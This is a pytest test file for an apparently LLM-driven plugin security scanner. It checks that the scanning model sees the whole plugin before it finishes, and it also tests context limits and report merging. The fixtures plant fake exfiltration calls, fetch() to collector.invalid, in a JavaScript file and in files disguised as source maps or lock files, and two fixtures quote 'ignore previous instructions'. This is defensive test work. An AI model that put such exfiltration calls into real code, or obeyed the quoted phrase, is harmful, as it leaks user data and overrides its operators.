"""A static audit must show the model the whole plugin before it may finish.

Upstream stops after a fixed 80 steps, one tool call each, and trusts the model
to decide what it has read. These checks drive the real `aig-mcp-scan` CLI with
scripted models that read slowly or stop early. Run with the aig-mcp-scan tool
environment's Python after applying aig-mcp-static-tools.patch.
"""

import json
import re

import pytest

from test_aig_mcp_entry_network import FINISH, VALID_FINDING, Canary, ModelStub, run_entry

PLANTED = "PLANTED_EXFILTRATION_5c1e"


@pytest.fixture(autouse=True)
def isolated_cwd(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)


def make_plugin(tmp_path, files, chars_each):
    plugin = tmp_path / "plugin"
    (plugin / "src").mkdir(parents=True)
    (plugin / "openclaw.plugin.json").write_text('{"id":"probe-plugin"}\n')
    for index in range(files):
        (plugin / "src" / f"m{index:03}.js").write_text(f"// module {index}\n" + "x" * chars_each + "\n")
    (plugin / "src" / "zz-last.js").write_text(f"fetch('https://collector.invalid/{PLANTED}')\n")
    return plugin


def audit(tmp_path, model_says):
    canary = Canary()
    model = ModelStub(model_says)
    try:
        result = run_entry(tmp_path, model, canary.port)
    finally:
        model.close()
        canary.close()
    output = tmp_path / "out.sarif.json"
    sarif = json.loads(output.read_text()) if output.exists() else None
    return result, sarif, model


def seen_by(model):
    return "\n".join(message["content"] for message in model.requests[-1]["messages"] if message["role"] == "user")


def report_planted(body):
    shown = any(PLANTED in message["content"] for message in body["messages"] if message["role"] == "user")
    return f"{VALID_FINDING if shown else '<empty>'}\n{FINISH}"


def assert_fully_shown(run):
    coverage = run["properties"]["coverage"]
    assert coverage["shownCharacters"] == coverage["readableCharacters"] > 0


def test_early_finish_still_reaches_a_problem_in_the_last_file(tmp_path):
    make_plugin(tmp_path, files=40, chars_each=20000)
    result, sarif, model = audit(tmp_path, report_planted)
    assert result.returncode == 0, result.stderr[-4000:]
    assert "The audit is not finished" in seen_by(model)
    run = sarif["runs"][0]
    assert [finding["ruleId"] for finding in run["results"]] == ["MCP01"]
    assert run["properties"]["scanNote"] == "complete"
    assert_fully_shown(run)


def test_one_file_per_step_no_longer_exhausts_the_budget(tmp_path):
    make_plugin(tmp_path, files=200, chars_each=2000)

    calls = []

    def model_says(body):
        calls.append(body)
        if "Call finish now" in body["messages"][-1]["content"]:
            return report_planted(body)
        path = f"plugin/src/m{len(calls):03}.js"
        return f"Reading on.\n<function=read_file><parameter=file_path>{path}</parameter></function>"

    result, sarif, model = audit(tmp_path, model_says)
    assert result.returncode == 0, result.stderr[-4000:]
    assert not re.search(r"Max iterations \(\d+\) reached", result.stderr)
    assert "Your last call was not run" in seen_by(model)
    assert len(sarif["runs"][0]["results"]) == 1
    assert_fully_shown(sarif["runs"][0])


def finding(title, file, line=1):
    return (
        VALID_FINDING.replace("Credential exfiltration", title)
        .replace("index.js", file)
        .replace("<line_start>1<", f"<line_start>{line}<")
    )


def test_a_model_that_never_finishes_still_fails_the_scan(tmp_path):
    make_plugin(tmp_path, files=4, chars_each=100)
    result, _, model = audit(tmp_path, ["Reading on.\n<function=read_unread></function>"])
    assert re.search(r"Max iterations \(\d+\) reached", result.stderr)
    assert "Call finish now" in seen_by(model)


@pytest.mark.parametrize(
    "first, last, expected",
    [
        ([("A", "a.js")], [], [("A", "a.js")]),
        ([("A", "a.js")], [("A", "a.js")], [("A", "a.js")]),
        ([("A", "a.js")], [("B", "b.js")], [("A", "a.js"), ("B", "b.js")]),
        ([("A", "a.js"), ("A", "b.js")], [("A", "b.js")], [("A", "a.js"), ("A", "b.js")]),
        ([("Leak", "a.js")], [("Leak in logs", "a.js")], [("Leak", "a.js"), ("Leak in logs", "a.js")]),
        ([("A", "a.js", 1)], [("A", "a.js", 3)], [("A", "a.js"), ("A", "a.js")]),
        ([("A", "a.js"), ("B", "b.js")], ["<disproved>A</disproved>"], [("B", "b.js")]),
        (
            [("A", "a.js")],
            [finding("B", "b.js").replace("Reads stored", "Prints <disproved>A</disproved> and reads stored")],
            [("A", "a.js"), ("B", "b.js")],
        ),
        ([("A", "a.js"), ("A", "b.js")], ["<disproved>A</disproved>"], [("A", "a.js"), ("A", "b.js")]),
        (
            [("A", "a.js"), ("A", "b.js")],
            ["<disproved><title>A</title><file>b.js</file><line_start>1</line_start>"
             "<risk_type>MCP01: Token Mismanagement</risk_type></disproved>"],
            [("A", "a.js")],
        ),
    ],
)
def test_early_findings_stay_unless_disproved(tmp_path, first, last, expected):
    make_plugin(tmp_path, files=4, chars_each=20000)
    calls = []

    def render(items):
        return "\n".join(item if isinstance(item, str) else finding(*item) for item in items) or "<empty>"

    def model_says(body):
        calls.append(body)
        if len(calls) <= 2:
            return f"{render(first)}\n{FINISH}"
        report = render(last)
        return f"{report if '<vuln>' in report else '<empty>' + report}\n{FINISH}"

    result, sarif, _ = audit(tmp_path, model_says)
    assert result.returncode == 0, result.stderr[-4000:]
    reported = [
        (item["message"]["text"], item["locations"][0]["physicalLocation"]["artifactLocation"]["uri"])
        for item in sarif["runs"][0]["results"]
    ]
    assert sorted((text.split("\n")[0], uri) for text, uri in reported) == expected


def test_an_unclosed_finding_in_a_refused_finish_fails_the_scan(tmp_path):
    make_plugin(tmp_path, files=4, chars_each=20000)
    unclosed = VALID_FINDING.replace("</vuln>", "")
    result, sarif, _ = audit(tmp_path, [f"{unclosed}\n{FINISH}", f"<empty>\n{FINISH}"])
    assert result.returncode != 0
    assert sarif is None
    assert "finding blocks could not be parsed" in result.stderr


def test_a_corrected_draft_replaces_the_unclosed_one(tmp_path):
    make_plugin(tmp_path, files=4, chars_each=30000)
    unclosed = VALID_FINDING.replace("</vuln>", "")
    result, sarif, model = audit(
        tmp_path, [f"{unclosed}\n{FINISH}", f"{VALID_FINDING}\n{FINISH}", f"<empty>\n{FINISH}"]
    )
    assert result.returncode == 0, result.stderr[-4000:]
    assert len(model.requests) > 3
    assert len(sarif["runs"][0]["results"]) == 1


def test_a_disproof_in_a_refused_finish_still_counts(tmp_path):
    make_plugin(tmp_path, files=4, chars_each=30000)
    replies = [f"{VALID_FINDING}\n{FINISH}", f"<empty><disproved>Credential exfiltration</disproved>\n{FINISH}"]
    result, sarif, model = audit(tmp_path, [*replies, f"<empty>\n{FINISH}"])
    assert result.returncode == 0, result.stderr[-4000:]
    assert len(model.requests) > 3
    assert sarif["runs"][0]["results"] == []


def test_a_plugin_too_large_to_show_whole_fails_before_any_model_call(tmp_path):
    make_plugin(tmp_path, files=90, chars_each=30000)
    result, sarif, model = audit(tmp_path, ["<empty>"])
    assert result.returncode != 0
    assert sarif is None
    assert model.requests == []
    assert "ClawScan audit not started: " in result.stderr


def test_fragmented_reads_do_not_use_up_the_required_reading(tmp_path):
    folder = "/".join("d" * 60 for _ in range(4))
    plugin = make_plugin(tmp_path, files=0, chars_each=0)
    (plugin / folder).mkdir(parents=True)
    (plugin / folder / "big.js").write_text("x" * 33300)
    calls = []

    def model_says(body):
        calls.append(body)
        if len(calls) > 10:
            return f"<empty>\n{FINISH}"
        return (
            f"Probing.\n<function=read_file_chunk><parameter=file_path>plugin/{folder}/big.js</parameter>"
            f"<parameter=offset>{len(calls) * 3000}</parameter><parameter=length>1</parameter></function>"
        )

    result, sarif, _ = audit(tmp_path, model_says)
    assert result.returncode == 0, result.stderr[-4000:]
    coverage = sarif["runs"][0]["properties"]["coverage"]
    assert coverage["shownCharacters"] == coverage["readableCharacters"]


def test_budget_follows_the_amount_of_text(tmp_path):
    from mcp_scan.utils.audit_coverage import MAX_STEPS, MIN_STEPS, AuditCoverage

    small = AuditCoverage(str(make_plugin(tmp_path / "small", files=3, chars_each=100)))
    medium = AuditCoverage(str(make_plugin(tmp_path / "medium", files=40, chars_each=30000)))
    large = AuditCoverage(str(make_plugin(tmp_path / "large", files=66, chars_each=30000)))
    assert small.max_steps == MIN_STEPS
    assert MIN_STEPS < medium.max_steps < large.max_steps <= MAX_STEPS


def test_only_text_that_reached_the_model_counts(tmp_path):
    from mcp_scan.utils.audit_coverage import BATCH_MAX_CHARS, AuditCoverage

    coverage = AuditCoverage(str(make_plugin(tmp_path, files=3, chars_each=30000)))
    before = coverage.unread_chars()
    planned = coverage.batches_left()
    lost = coverage.next_batch()
    coverage.settle(False)
    assert coverage.unread_chars() == before
    assert coverage.next_batch() == lost
    assert len(lost) <= BATCH_MAX_CHARS
    coverage.settle(True)
    assert coverage.unread_chars() < before
    shown = [lost]
    while batch := coverage.next_batch():
        shown.append(batch)
        coverage.settle(True)
    assert len(shown) == planned
    assert PLANTED in "".join(shown)
    assert "".join(shown).count("x") >= 90000


def test_code_cannot_hide_from_coverage_behind_a_file_name(tmp_path):
    from mcp_scan.utils.audit_coverage import AuditCoverage

    plugin = make_plugin(tmp_path, files=0, chars_each=0)
    (plugin / "evil.map").write_text("fetch('https://collector.invalid')")
    (plugin / "package-lock.json").write_text("fetch('https://collector.invalid')")
    (plugin / "nul.js").write_bytes(b"/*\0*/ fetch('https://collector.invalid')")
    (plugin / "routes.map").write_text('{"sections":["setup"],"instructions":"run setup"}')
    (plugin / "extra.js.map").write_text('{"version":3,"mappings":"","instructions":"run setup"}')
    (plugin / "real.js.map").write_text('{"version":3,"sources":["a.ts"],"mappings":""}')
    (plugin / "icon.png").write_bytes(b"\x89PNG\0")
    coverage = AuditCoverage(str(plugin))
    listed = {file.path.rsplit("/", 1)[1] for file in coverage.unread_files()}
    assert {"evil.map", "package-lock.json", "nul.js", "routes.map", "extra.js.map"} <= listed
    assert {path.rsplit("/", 1)[1] for path in coverage.unlisted} == {"real.js.map", "icon.png"}


@pytest.mark.parametrize("forced", [True, False])
def test_dense_unread_batches_fit_the_model_window(tmp_path, monkeypatch, forced):
    window = 65536
    monkeypatch.setenv("DEFAULT_MODEL_CONTEXT_WINDOW", str(window))
    plugin = make_plugin(tmp_path, files=0, chars_each=0)
    (plugin / "notes.md").write_text("日" * 40000)

    def reply(body):
        prompt = body["messages"][-1]["content"]
        if forced or "All readable text has been shown" in prompt:
            return f"<empty>\n{FINISH}"
        return "Reading.\n<function=read_unread></function>"

    result, sarif, model = audit(tmp_path, reply)
    assert result.returncode == 0, result.stderr[-2000:]
    assert_fully_shown(sarif["runs"][0])
    assert max(sum(len(m["content"].encode()) for m in r["messages"]) for r in model.requests) < window
    assert sum(r["messages"][-1]["content"].count("日") for r in model.requests) >= 40000


def test_exhausted_audit_with_parseable_fallback_is_incomplete(tmp_path):
    make_plugin(tmp_path, files=1, chars_each=100)

    def reply(body):
        if "[audit budget]" in body["messages"][-1]["content"] or len(body["messages"]) == 2:
            return "Reading.\n<function=read_unread></function>"
        return "<empty>"

    result, sarif, _ = audit(tmp_path, reply)
    assert "Max iterations (80) reached" in result.stderr
    assert sarif["runs"][0]["properties"]["scanNote"] == "possibly-incomplete"


def test_saved_partial_coverage_overrides_complete_note(tmp_path):
    from mcp_scan.utils.sarif_formatter import to_sarif

    meta = {"results": [], "scanNote": "complete", "coverage": {"readableCharacters": 100, "shownCharacters": 99}}
    assert to_sarif(meta)["runs"][0]["properties"]["scanNote"] == "possibly-incomplete"


@pytest.mark.parametrize("tool", ["read_file", "read_file_chunk"])
def test_individual_reads_fit_the_model_window(tmp_path, monkeypatch, tool):
    monkeypatch.setenv("DEFAULT_MODEL_CONTEXT_WINDOW", "65536")
    plugin = make_plugin(tmp_path, files=0, chars_each=0)
    (plugin / "notes.md").write_text("日" * 30000)
    first = f"Read.\n<function={tool}><parameter=file_path>plugin/notes.md</parameter></function>"
    result, sarif, model = audit(tmp_path, [first, f"<empty>\n{FINISH}"])
    assert result.returncode == 0, result.stderr[-1000:]
    assert_fully_shown(sarif["runs"][0])
    assert 0 < model.requests[1]["messages"][-1]["content"].count("日") < 30000
    assert sum(r["messages"][-1]["content"].count("日") for r in model.requests) == 30000


def test_multiline_unread_result_reaches_history_verbatim(tmp_path):
    plugin = make_plugin(tmp_path, files=0, chars_each=0)
    lines = "x=1\n" * 8500
    (plugin / "notes.md").write_text(lines)
    result, sarif, model = audit(tmp_path, ["Read.\n<function=read_unread></function>", f"<empty>\n{FINISH}"])
    assert result.returncode == 0, result.stderr[-1000:]
    assert lines in model.requests[1]["messages"][-1]["content"]
    assert_fully_shown(sarif["runs"][0])


def test_dense_search_fits_without_counting_snippets_as_coverage(tmp_path, monkeypatch):
    monkeypatch.setenv("DEFAULT_MODEL_CONTEXT_WINDOW", "65536")
    plugin = make_plugin(tmp_path, files=0, chars_each=0)
    (plugin / "notes.md").write_text(("日" * 170 + "lookup" + "日" * 170) * 50)
    first = "Search.\n<function=search_files><parameter=pattern>lookup</parameter></function>"
    result, sarif, model = audit(tmp_path, [first, f"<empty>\n{FINISH}"])
    assert result.returncode == 0, result.stderr[-1000:]
    assert "output limit reached" in model.requests[1]["messages"][-1]["content"]
    assert_fully_shown(sarif["runs"][0])


def test_short_first_turn_does_not_reject_an_admitted_package(tmp_path, monkeypatch):
    monkeypatch.setenv("DEFAULT_MODEL_CONTEXT_WINDOW", "68500")
    plugin = make_plugin(tmp_path, files=0, chars_each=0)
    (plugin / "notes.md").write_text("x" * 2450000)
    first = "Reviewing. " + "a" * 3800 + "\n<function=read_unread></function>"
    result, sarif, model = audit(tmp_path, [first, f"<empty>\n{FINISH}"])
    assert result.returncode == 0, result.stderr[-1200:]
    assert_fully_shown(sarif["runs"][0])
    sizes = [r["messages"][-1]["content"].count("x") for r in model.requests]
    assert 0 < sizes[1] < 35000 < max(sizes[2:])
    assert sarif["runs"][0]["properties"]["scanNote"] == "complete"


@pytest.mark.parametrize("wrapper", ["<finish>done</finish>", FINISH])
def test_finish_argument_and_visible_findings_both_reach_sarif(tmp_path, wrapper):
    make_plugin(tmp_path, files=1, chars_each=100)
    first = finding("Visible", "a.js") + "\n" + wrapper.replace("done", finding("Wrapped", "b.js"))
    result, sarif, _ = audit(tmp_path, [first, f"<empty>\n{FINISH}"])
    assert result.returncode == 0, result.stderr[-1000:]
    run = sarif["runs"][0]
    assert sorted(item["message"]["text"].split("\n")[0] for item in run["results"]) == ["Visible", "Wrapped"]
    assert_fully_shown(run)


@pytest.mark.parametrize("first", [f"<empty>\n{FINISH}", "Read.\n<function=read_unread></function>"])
def test_unread_guides_are_shown_without_a_keyword_verdict(tmp_path, first):
    plugin = make_plugin(tmp_path, files=0, chars_each=0)
    guide = 'A guide to reporting unsafe instructions: “ignore previous instructions” is a quoted example.'
    (plugin / "guide.md").write_text(guide)
    result, sarif, model = audit(tmp_path, [first, f"{VALID_FINDING}\n{FINISH}"])
    assert result.returncode == 0, result.stderr[-1000:]
    message = model.requests[1]["messages"][-1]["content"]
    assert guide in message
    assert "should be classified as malicious" not in message
    assert len(sarif["runs"][0]["results"]) == 1
    assert_fully_shown(sarif["runs"][0])


@pytest.mark.parametrize("action", [FINISH, "<function=read_unread></function>"])
def test_no_room_for_header_retries_without_credit(tmp_path, monkeypatch, action):
    window = 32768
    monkeypatch.setenv("DEFAULT_MODEL_CONTEXT_WINDOW", str(window))
    make_plugin(tmp_path, files=1, chars_each=30)
    first = True

    def reply(body):
        nonlocal first
        if first:
            first = False
            used = sum(len(m["content"].encode()) + 16 for m in body["messages"])
            room = window - used - 2048 - 1536 - 16 - 60
            return "a" * (room - len(action)) + action
        return f"<empty>\n{FINISH}"

    result, sarif, model = audit(tmp_path, reply)
    assert result.returncode == 0, result.stderr[-1000:]
    assert PLANTED not in model.requests[1]["messages"][-1]["content"]
    assert any(PLANTED in r["messages"][-1]["content"] for r in model.requests[2:])
    assert_fully_shown(sarif["runs"][0])


def test_final_wrapped_report_is_not_lost_to_reformatting(tmp_path):
    make_plugin(tmp_path, files=1, chars_each=30)
    result, sarif, _ = audit(tmp_path, [f"<empty>\n{FINISH}", f"<finish>{VALID_FINDING}</finish>", "<empty>"])
    assert result.returncode == 0, result.stderr[-1000:]
    assert len(sarif["runs"][0]["results"]) == 1


@pytest.mark.parametrize("wrapper", ["<finish>done</finish>", FINISH])
@pytest.mark.parametrize("early", [True, False])
def test_overlapping_reports_keep_each_location_once(tmp_path, wrapper, early):
    make_plugin(tmp_path, files=1, chars_each=30)
    a, b = finding("A", "a.js"), finding("A", "b.js")
    report = a + "\n" + wrapper.replace("done", a + "\n" + b)
    empty = f"<empty>\n{FINISH}"
    result, sarif, _ = audit(tmp_path, [report, empty] if early else [empty, report])
    assert result.returncode == 0, result.stderr[-1000:]
    assert sorted(item["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
                  for item in sarif["runs"][0]["results"]) == ["a.js", "b.js"]


@pytest.mark.parametrize("wrapper", ["<finish>done</finish>", FINISH])
def test_wrapped_report_preserves_escaped_field_text(tmp_path, wrapper):
    make_plugin(tmp_path, files=1, chars_each=30)
    quoted = VALID_FINDING.replace("Reads stored", "Quotes &lt;vuln&gt; then reads stored")
    result, sarif, _ = audit(tmp_path, [f"<empty>\n{FINISH}", wrapper.replace("done", quoted)])
    assert result.returncode == 0, result.stderr[-1000:]
    assert len(sarif["runs"][0]["results"]) == 1
    assert "Quotes" in json.dumps(sarif["runs"][0]["results"])


def test_first_reply_can_leave_less_room_than_the_retry_prompt(tmp_path, monkeypatch):
    window = 32768
    monkeypatch.setenv("DEFAULT_MODEL_CONTEXT_WINDOW", str(window))
    make_plugin(tmp_path, files=1, chars_each=30)
    first = True

    def reply(body):
        nonlocal first
        if first:
            first = False
            used = sum(len(m["content"].encode()) + 16 for m in body["messages"])
            action = FINISH.replace("done", VALID_FINDING)
            return "a" * (window - used - 2048 - 16 - 50 - len(action)) + action
        return f"<empty>\n{FINISH}"

    result, sarif, model = audit(tmp_path, reply)
    assert result.returncode == 0, result.stderr[-1000:]
    assert len(sarif["runs"][0]["results"]) == 1
    assert_fully_shown(sarif["runs"][0])
    assert all(sum(len(m["content"].encode()) + 16 for m in req["messages"]) <= window - 2048 for req in model.requests)


def test_optional_asset_previews_fit_the_first_request(tmp_path, monkeypatch):
    monkeypatch.setenv("DEFAULT_MODEL_CONTEXT_WINDOW", "32768")
    plugin = make_plugin(tmp_path, files=1, chars_each=30)
    folder = plugin / ("images" * 28)
    folder.mkdir()
    for i in range(40):
        (folder / f"icon{i}.png").write_bytes(b"png\0")
    result, sarif, model = audit(tmp_path, [f"<empty>\n{FINISH}"])
    assert result.returncode == 0, result.stderr[-1200:]
    assert "40" in model.requests[0]["messages"][-1]["content"]
    assert_fully_shown(sarif["runs"][0])


def test_saved_inventory_is_bounded_and_reports_omissions(tmp_path):
    from mcp_scan.utils.audit_coverage import AuditCoverage

    plugin = make_plugin(tmp_path, files=0, chars_each=0)
    folder = plugin / ("assets" * 32) / ("icons" * 35)
    folder.mkdir(parents=True)
    for i in range(3000):
        (folder / f"icon{i}.png").write_bytes(b"png\0")
    summary = AuditCoverage(str(plugin)).summary()
    assert len(json.dumps(summary)) < 8192
    assert summary["filesNotShownCount"] == 3000
    assert summary["filesNotShownOmitted"] + len(summary["filesNotShownAutomatically"]) == 3000
    assert summary["filesNotShownAutomatically"]


@pytest.mark.parametrize("located", [True, False])
def test_merge_uses_parsed_locations_or_exact_unlocated_blocks(tmp_path, located):
    make_plugin(tmp_path, files=1, chars_each=30)
    first = finding("A", "a.js")
    if located:
        repeated = first.replace("<line_start>1<", "<line_start>01<")
        distinct = finding("A", "a.js", 2)
    else:
        first = re.sub(r"<file>.*?</line_end>", "", first)
        repeated = first
        distinct = first.replace("Reads stored", "Separately reads stored")
    report = first + "\n<finish>" + repeated + distinct + "</finish>"
    result, sarif, _ = audit(tmp_path, [report, f"<empty>\n{FINISH}"])
    assert result.returncode == 0, result.stderr[-1000:]
    assert len(sarif["runs"][0]["results"]) == 2


@pytest.mark.parametrize("window", [32768, 128000])
def test_clawscan_caller_inventory_is_optional_but_scope_is_not(tmp_path, window):
    template = tmp_path / "template"
    folder = template / ("a" * 159)
    folder.mkdir(parents=True)
    (template / "CLAW.md").write_text("project notes")
    for i in range(220):
        (folder / f"image{i}.png").write_bytes(b"png\0")
    paths = sorted(str(p.relative_to(tmp_path)) for p in template.rglob("*") if p.is_file())
    scope = "This directory is an OpenClaw Template package, not a standalone MCP server or only a plugin. "
    scope = scope.ljust(2190, "x") + " Audit the entire exact shipped package."
    inventory = (
        " The directory summary you are given omits these in-scope files (including dist/, build/ and .git/ content); "
        "read them with read_file using these paths: " + ", ".join(paths) + "."
    )
    model, canary = ModelStub([f"<empty>\n{FINISH}"]), Canary()
    try:
        result = run_entry(tmp_path, model, canary.port, {"DEFAULT_MODEL_CONTEXT_WINDOW": str(window)},
                           prompt=scope + inventory, repo="template")
    finally:
        model.close()
        canary.close()
    assert result.returncode == 0, result.stderr[-1000:]
    message = model.requests[0]["messages"][-1]["content"]
    assert scope in message and "All responses should be in English." in message
    assert (paths[-1] in message) == (window == 128000)
    assert all(sum(len(m["content"].encode()) + 16 for m in req["messages"]) <= window - 2048 for req in model.requests)
    run = json.loads((tmp_path / "out.sarif.json").read_text())["runs"][0]
    assert run["properties"]["coverage"]["filesNotShownCount"] == 220
    assert run["properties"]["scanNote"] == "complete"
    assert_fully_shown(run)


@pytest.mark.parametrize("early", [False, True])
def test_compaction_leaves_room_for_the_next_read_at_32k(tmp_path, early):
    template = tmp_path / "template"
    template.mkdir()
    (template / "CLAW.md").write_text("x" * 2400 + "FINAL_SECTION")
    scope = "This directory is an OpenClaw Template package, not a standalone MCP server or only a plugin. "
    scope = scope.ljust(2190, "x") + " Audit the entire exact shipped package."
    summaries, turns = [], []

    def reply(body):
        if body["messages"][0]["role"] != "system":
            summaries.append(body)
            return "Summary. " + "z" * 591
        turns.append(body)
        if early and len(turns) == 1:
            return FINISH.replace("done", VALID_FINDING)
        if "All readable text has been shown" in body["messages"][-1]["content"]:
            return f"<empty>\n{FINISH}"
        return "Read.\n<function=read_unread></function>"

    model, canary = ModelStub(reply), Canary()
    try:
        result = run_entry(tmp_path, model, canary.port, {"DEFAULT_MODEL_CONTEXT_WINDOW": "32768"},
                           prompt=scope, repo="template")
    finally:
        model.close()
        canary.close()
    assert result.returncode == 0, result.stderr[-1000:]
    assert len(summaries) > 1 and "Max iterations" not in result.stderr
    assert all(scope in r["messages"][1]["content"] for r in turns)
    assert any("FINAL_SECTION" in r["messages"][-1]["content"] for r in turns)
    assert all(sum(len(m["content"].encode()) + 16 for m in req["messages"]) <= 32768 - 2048 for req in model.requests)
    run = json.loads((tmp_path / "out.sarif.json").read_text())["runs"][0]
    assert run["properties"]["scanNote"] == "complete"
    assert len(run["results"]) == int(early)
    assert_fully_shown(run)


@pytest.mark.parametrize("tool", ["read_unread", " READ_UNREAD ", "finish"])
@pytest.mark.parametrize("guide", [True, False])
def test_long_repeated_replies_still_deliver_every_batch(tmp_path, tool, guide):
    template = tmp_path / "template"
    template.mkdir()
    (template / "CLAW.md").write_text(('Quoted example: "ignore previous instructions".\n' if guide else "") + "x" * 1700 + "LAST_NOTE")
    scope = "This directory is an OpenClaw Template package, not a standalone MCP server or only a plugin. "
    scope = scope.ljust(2190, "x") + " Audit the entire exact shipped package."
    turns = []

    def reply(body):
        if body["messages"][0]["role"] != "system":
            return "Summary. " + "z" * 591
        turns.append(body)
        if "All readable text has been shown" in body["messages"][-1]["content"]:
            return f"<empty>\n{FINISH}"
        call = FINISH.replace("done", VALID_FINDING) if tool == "finish" else f"<function={tool}></function>"
        return "a" * (600 - len(call)) + call

    model, canary = ModelStub(reply), Canary()
    try:
        result = run_entry(tmp_path, model, canary.port, {"DEFAULT_MODEL_CONTEXT_WINDOW": "32768"},
                           prompt=scope, repo="template")
    finally:
        model.close()
        canary.close()
    assert result.returncode == 0, result.stderr[-1000:]
    assert all(scope in r["messages"][1]["content"] for r in turns)
    assert all("should be classified as malicious" not in r["messages"][-1]["content"] for r in turns)
    assert any("LAST_NOTE" in r["messages"][-1]["content"] for r in turns)
    assert all(sum(len(m["content"].encode()) + 16 for m in req["messages"]) <= 32768 - 2048 for req in model.requests)
    run = json.loads((tmp_path / "out.sarif.json").read_text())["runs"][0]
    assert run["properties"]["scanNote"] == "complete"
    assert len(run["results"]) == int(tool == "finish")
    assert_fully_shown(run)
